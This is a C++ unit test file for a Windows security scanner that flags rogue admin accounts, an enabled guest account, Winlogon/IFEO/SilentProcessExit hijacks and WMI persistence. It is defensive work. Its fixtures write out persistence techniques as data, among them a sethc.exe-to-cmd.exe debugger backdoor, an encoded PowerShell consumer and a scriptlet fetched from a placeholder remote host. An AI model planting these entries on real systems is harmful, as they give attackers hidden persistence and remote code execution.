// Accounts, Winlogon/IFEO/AppInit/SilentProcessExit and WMI consumers.
#include "lang.h"
#include "horus/system.h"

#include <cstdio>

static int failed = 0, passed = 0;
#define CHECK(cond) do { if (cond) ++passed; else { ++failed; std::printf("FAIL %s:%d  %s\n", __FILE__, __LINE__, #cond); } } while (0)

using namespace horus;
using namespace horus::sys;

int main() {
    const std::string me = "S-1-5-21-1-2-3-1001";
    std::vector<Account> normal = {
        {"PC\\Administrator", "S-1-5-21-1-2-3-500", false, true, false},   // built-in, disabled
        {"PC\\ahmed", me, true, true, false},                               // the person scanning
        {"PC\\Guest", "S-1-5-21-1-2-3-501", false, false, true},            // disabled guest (Windows sets "no password" on it)
        {"PC\\kids", "S-1-5-21-1-2-3-1002", true, false, false},
        {"CORP\\Domain Admins", "S-1-5-21-9-9-9-512", true, true, false},
    };
    CHECK(checkAccounts(normal, me).empty());

    auto bad = normal;
    bad.push_back({"PC\\support", "S-1-5-21-1-2-3-1003", true, true, true});   // extra admin, no password required
    bad[2].enabled = true;                                                     // guest on
    auto a = checkAccounts(bad, me);
    CHECK(threeLanguages(a));
    CHECK(a.size() == 3);
    if (a.size() == 3) {
        CHECK(a[0].key == "extra-admins" && a[0].evidence.size() == 1 && a[0].evidence[0] == "Administrators: PC\\support");
        CHECK(a[1].key == "guest-enabled");
        CHECK(a[2].key == "password-not-required" && a[2].sev == Sev::High);
    }
    // scanned from another admin account: the first one becomes "extra"
    CHECK(checkAccounts(normal, "S-1-5-21-1-2-3-1002").size() == 1);

    Hijacks clean;
    clean.winlogonShell = "explorer.exe";
    clean.winlogonUserinit = "C:\\Windows\\system32\\userinit.exe,";
    clean.appInitDlls = "C:\\x.dll";   // listed but LoadAppInit_DLLs = 0: inactive
    CHECK(checkHijacks(clean).empty());
    Hijacks lower = clean; lower.winlogonUserinit = "c:\\windows\\SYSTEM32\\Userinit.exe";
    CHECK(checkHijacks(lower).empty());

    Hijacks h = clean;
    h.winlogonUserinit = "C:\\Windows\\system32\\userinit.exe, C:\\Users\\Public\\u.exe";
    h.winlogonShell = "explorer.exe, C:\\ProgramData\\s.exe";
    h.userShell = "C:\\Users\\x\\AppData\\Roaming\\s.exe";
    h.loadAppInit = true;
    h.ifeoDebuggers = {{"sethc.exe", "C:\\Windows\\System32\\cmd.exe"}};
    h.silentExit = {{"notepad.exe", "C:\\Users\\Public\\m.exe"}};
    auto hj = checkHijacks(h);
    CHECK(threeLanguages(hj));
    CHECK(hj.size() == 1 && hj[0].sev == Sev::High && hj[0].ioc && hj[0].evidence.size() == 6);
    if (hj.size() == 1 && hj[0].evidence.size() == 6) CHECK(hj[0].evidence[4] == "IFEO Debugger: sethc.exe -> C:\\Windows\\System32\\cmd.exe");

    CHECK(checkWmi({{"NTEventLogEventConsumer", "SCM Event Log Consumer", ""}}).empty());
    auto w = checkWmi({{"NTEventLogEventConsumer", "SCM Event Log Consumer", ""},
                       {"CommandLineEventConsumer", "Updater", "powershell -enc SQBFAFgA"},
                       {"ActiveScriptEventConsumer", "Js", "GetObject(\"script:https://x.example/a.sct\")"}});
    CHECK(threeLanguages(w));
    CHECK(w.size() == 1 && w[0].key == "wmi-persistence" && w[0].evidence.size() == 2);

    std::printf("%d passed, %d failed\n", passed, failed);
    return failed ? 1 : 0;
}
